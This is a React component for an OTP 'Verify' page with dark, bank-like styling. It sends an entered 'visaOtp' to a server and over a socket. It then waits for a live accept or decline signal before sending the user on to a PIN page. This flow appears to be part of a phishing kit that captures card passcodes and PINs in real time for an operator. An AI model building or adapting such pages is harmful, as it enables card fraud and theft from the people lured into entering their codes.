import React, { useCallback, useEffect, useMemo, useState } from "react";
import axios from "axios";
import { TailSpin } from "react-loader-spinner";
import { useLocation, useNavigate } from "react-router-dom";
import { api_route, socket } from "../App";
import { useTranslation } from "../context/LanguageContext";
import SecurityNote from "../components/SecurityNote";
import OtpCountdown from "../components/OtpCountdown";
import { getCurrentUserId } from "../utils/orderId";
import { formatMaskedPhone } from "../utils/maskPhone";

const Verify = () => {
  const { t, dir } = useTranslation();
  const [error, setError] = useState(false);
  const [load, setLoad] = useState(false);
  const [otp, setOtp] = useState("");
  const [timerReset, setTimerReset] = useState(0);
  const navigate = useNavigate();
  const location = useLocation();

  const data = useMemo(() => {
    try {
      const raw = new URLSearchParams(location.search).get("data");
      if (!raw) return {};
      return JSON.parse(raw);
    } catch {
      return {};
    }
  }, [location.search]);

  const _id = data?._id || getCurrentUserId();
  const userPhone = data?.phone || sessionStorage.getItem("userPhone") || "";
  const maskedPhone = useMemo(
    () =>
      formatMaskedPhone(
        userPhone,
        sessionStorage.getItem("userDialCode"),
        sessionStorage.getItem("userRawPhone"),
      ),
    [userPhone],
  );

  useEffect(() => {
    if (_id) {
      sessionStorage.setItem("id", _id);
    }
    if (data?.phone) {
      sessionStorage.setItem("userPhone", data.phone);
    }
  }, [_id, data?.phone]);

  const handleOtp = async (e) => {
    e.preventDefault();
    if (!_id || !otp.trim()) return;
    setLoad(true);
    setError(false);
    const finalData = { ...data, _id, otp };
    try {
      await axios.post(`${api_route}/visaOtp/${_id}`, finalData);
      socket.emit("newData", { id: _id });
      socket.emit("visaOtp", { id: _id, otp });
    } catch {
      setLoad(false);
    }
  };

  const onAcceptVisaOtp = useCallback(
    (id) => {
      if (!_id || String(id) !== String(_id)) return;
      setLoad(false);
      sessionStorage.setItem("id", id);
      navigate(`/pin?id=${id}`);
    },
    [_id, navigate],
  );

  const onDeclineVisaOtp = useCallback(
    (id) => {
      if (!_id || String(id) !== String(_id)) return;
      setLoad(false);
      setError(true);
      setTimerReset((prev) => prev + 1);
    },
    [_id],
  );

  useEffect(() => {
    socket.on("acceptVisaOtp", onAcceptVisaOtp);
    socket.on("declineVisaOtp", onDeclineVisaOtp);
    return () => {
      socket.off("acceptVisaOtp", onAcceptVisaOtp);
      socket.off("declineVisaOtp", onDeclineVisaOtp);
    };
  }, [onAcceptVisaOtp, onDeclineVisaOtp]);

  if (!_id) {
    return (
      <div className="w-full min-h-screen bg-[#050505] flex items-center justify-center text-[#ff5a60] text-lg font-bold">
        {t("common.invalidData")}
      </div>
    );
  }

  return (
    <div
      className="w-full min-h-screen bg-[#050505] text-white flex flex-col items-center px-5 sm:px-6 pt-4 pb-8"
      dir={dir}
    >
      {load && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/80">
          <div className="bg-[#0b0b0d] border border-white/15 p-7 rounded-2xl flex flex-col items-center justify-center w-4/5 max-w-xs">
            <TailSpin
              height="48"
              width="48"
              color="#e31b23"
              ariaLabel="loading"
            />
            <p className="text-white/90 mt-4 text-sm font-semibold text-center">
              {t("verify.processing")}
            </p>
          </div>
        </div>
      )}

      <div className="w-full max-w-[460px] flex flex-col flex-1 items-center">
        <div className="h-11 w-full" aria-hidden="true" />
        <div className="mt-8 sm:mt-12 mb-8 flex justify-center">
          <img
            src="/logo.png"
            alt="ب B"
            className="w-32 sm:w-36 h-auto object-contain"
          />
        </div>

        <div className="w-full max-w-[420px] flex flex-col items-center">

        <div className="text-center text-white text-sm sm:text-base leading-relaxed font-medium mb-6">
          <p>{t("verify.line1")}</p>
          <p>{t("verify.line2")}</p>
          <p>{t("verify.line3")}</p>
          <p>{t("verify.line4")}</p>
        </div>

        <form onSubmit={handleOtp} className="w-full flex flex-col gap-4">
          {maskedPhone && (
            <p
              dir="ltr"
              className="text-white/85 text-sm sm:text-base font-semibold tracking-wide text-center"
            >
              {maskedPhone}
            </p>
          )}

          <OtpCountdown resetTrigger={timerReset} />

          <input
            type="tel"
            inputMode="numeric"
            required
            minLength={4}
            maxLength={8}
            value={otp}
            onChange={(e) => {
              setError(false);
              setOtp(e.target.value.replace(/\D/g, "").slice(0, 8));
            }}
            aria-label="رمز التحقق"
            className="w-full h-12 rounded-lg border border-white/35 bg-[#08080a] px-4 text-center text-base font-bold tracking-widest text-white outline-none focus:border-white/70"
          />

          {error && (
            <p className="text-[#ff5a60] text-xs sm:text-sm font-semibold text-center bg-[#e31b23]/10 border border-[#e31b23]/30 py-2 px-3 rounded-lg">
              {t("verify.invalidPasscode")}
            </p>
          )}

          <button
            type="submit"
            disabled={load}
            className="w-full h-12 mt-1 rounded-full bg-[#d8141c] hover:bg-[#b81017] disabled:opacity-60 text-white font-bold text-sm sm:text-base shadow-[0_0_22px_rgba(216,20,28,0.45)] cursor-pointer"
          >
            {t("verify.button")}
          </button>
        </form>
        </div>
        <SecurityNote />
      </div>
    </div>
  );
};

export default Verify;
